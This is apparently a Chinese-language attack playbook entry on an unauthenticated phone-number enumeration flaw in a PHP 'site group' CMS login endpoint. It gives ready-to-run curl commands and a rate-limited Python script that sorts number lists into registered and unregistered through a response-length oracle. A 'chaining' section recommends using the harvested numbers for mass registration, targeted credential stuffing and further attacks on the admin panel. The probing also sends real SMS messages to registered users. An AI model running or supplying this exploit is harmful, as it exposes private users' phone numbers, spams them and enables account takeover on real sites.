# 站群 CMS /ajax/login_ajax.php?action=loginsms 未授权手机号注册状态枚举

## 适用指纹 / 前置条件

- 目标为 PHP 站群 CMS / 企业站程序族：首页 `<title>` 是公司名、带 `360-site-verification` / `baidu-site-verification` / `sogou_site_verification` 之类站长验证 meta；会员中心路径 `/account/`；后台 `/admin/login.php`（同族后台另见知识库 `zhanqun-cms-admin-login-secode-captcha-leak-bypass`）。
- 入口必须可达：`/ajax/login_ajax.php?action=loginsms`。
- **无需任何 Cookie / Token / 会话 / 验证码**。
- 本机挂代理时必须 `curl --noproxy '*'`（或 Python `requests.Session().trust_env=False`），否则代理页会造出假 200；域名多 A 记录时用 `--resolve <HOST>:443:<源站IP>` 钉住源站。

## 单发验证（一条命令定性）

```bash
# 基线：先打一个自己控制、确定未注册的号（应为 105B 中文提示）
curl -sk --noproxy '*' -X POST --data-urlencode "mobile=13900001111" \
  "https://<HOST>/ajax/login_ajax.php?action=loginsms" -w '\n[%{http_code}/%{size_download}B]\n'

# 目标号
curl -sk --noproxy '*' -X POST --data-urlencode "mobile=<目标手机号>" \
  "https://<HOST>/ajax/login_ajax.php?action=loginsms" -w '\n[%{http_code}/%{size_download}B]\n'
```

需要钉源站时：

```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<源站IP> -X POST \
  --data-urlencode "mobile=<目标手机号>" \
  "https://<HOST>/ajax/login_ajax.php?action=loginsms"
```

## 判据（两档响应体，稳定可分）

| 响应 | 含义 |
|---|---|
| HTTP 200，4 字节正文 `null` | **已注册**（进入短信发码分支，网关返回空，程序直接 echo 出 null） |
| HTTP 200，105 字节 `{"result":0,"msg":"该手机号码还没注册，请先注册"}` | **未注册** |

实测样本（2026-11-09，同一 HOST、零凭据）：

```
13800138000 -> null                                  [200/4B]
13800138001 -> null                                  [200/4B]
13900001111 -> {"result":0,"msg":"该手机号码还没注册，请先注册"}   [200/105B]
13512345678 -> {"result":0,"msg":"该手机号码还没注册，请先注册"}   [200/105B]
18688889999 -> {"result":0,"msg":"该手机号码还没注册，请先注册"}   [200/105B]
17700001234 -> {"result":0,"msg":"该手机号码还没注册，请先注册"}   [200/105B]
13900002222 -> {"result":0,"msg":"该手机号码还没注册，请先注册"}   [200/105B]
13800138002 -> {"result":0,"msg":"该手机号码还没注册，请先注册"}   [200/105B]
同一未注册号 10s 后重放 -> 同样 105B（无随机化，判据稳定）
```

补充两点（能减少误判）：

- 11 位纯数字即进入判定，**没有严格运营商号段校验**（`10000000000` 也会返回 105B 的「还没注册」文案），所以不能拿「非法号段」当对照，必须用「确定未注册的同格式号」当对照。
- 判据看**正文长度**比看正文内容快：4B vs 105B；但脚本里仍建议同时匹配 `还没注册` 关键字，避免站点改文案后静默错判。

## 批量枚举脚本

```python
#!/usr/bin/env python3
# 站群 CMS loginsms 手机号注册状态枚举（限速、单线程）
import re, time, sys, requests

HOST = "https://<HOST>"
URL  = HOST + "/ajax/login_ajax.php?action=loginsms"
S    = requests.Session()
S.trust_env = False          # 忽略系统代理，防止代理页造成假 200
S.verify    = False
S.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "X-Requested-With": "XMLHttpRequest",
})

def probe(mobile: str) -> str:
    r = S.post(URL, data={"mobile": mobile}, timeout=15)
    body = r.text.strip()
    if body == "null":
        return "REGISTERED"
    if "还没注册" in body:
        return "NONE"
    return "UNKNOWN:" + body[:80]

if __name__ == "__main__":
    for m in [l.strip() for l in open(sys.argv[1]) if l.strip()]:
        v = probe(m)
        print(f"{m}\t{v}", flush=True)
        if v.startswith("REGISTERED"):
            open("hits.txt", "a").write(m + "\n")
        time.sleep(1.5)      # 已注册号会真发短信，务必限速
```

## 串联价值

- 该程序族的注册流程**本身不校验手机号归属/短信验证码**，此 oracle 圈出的真实手机号可直接用于批量注册与定向撞库（先确认站内确有该用户，再打登录/找回分支）。
- 同一 HOST 上往往还能配合 `/admin/login.php` 验证码明文回显（见 `zhanqun-cms-admin-login-secode-captcha-leak-bypass`）继续往后台推进。

## 失败/误判常见原因

1. **拿到假 200**：本机有系统/企业代理，没加 `--noproxy '*'` 或没设 `trust_env=False` → 返回的是代理页/拦截页。先 `curl -I` 看 `Server`/`Via` 确认是否真的到了源站。
2. **域名解析到 CDN 或另一台机**：多 A 记录时用 `--resolve` 钉源站 IP；不同节点行为可能不同。
3. **响应变成统一 500 / 空**：入口路径被改（`/ajax/` 前缀或控制器名变更），或该站点未启用短信登录；先在登录页 JS 里 grep `login_ajax.php` 与 `loginsms` 确认实际路径。
4. **被频控**：连续打同一个号可能触发发码冷却，表现为已注册号也返回非 `null`；控制节奏、单线程、隔 1~2s，并对同一号 10s 后重放复核。
5. **把「未注册」误读成「已注册」**：必须以确定未注册的同格式号做基线对照，不能只看单次响应。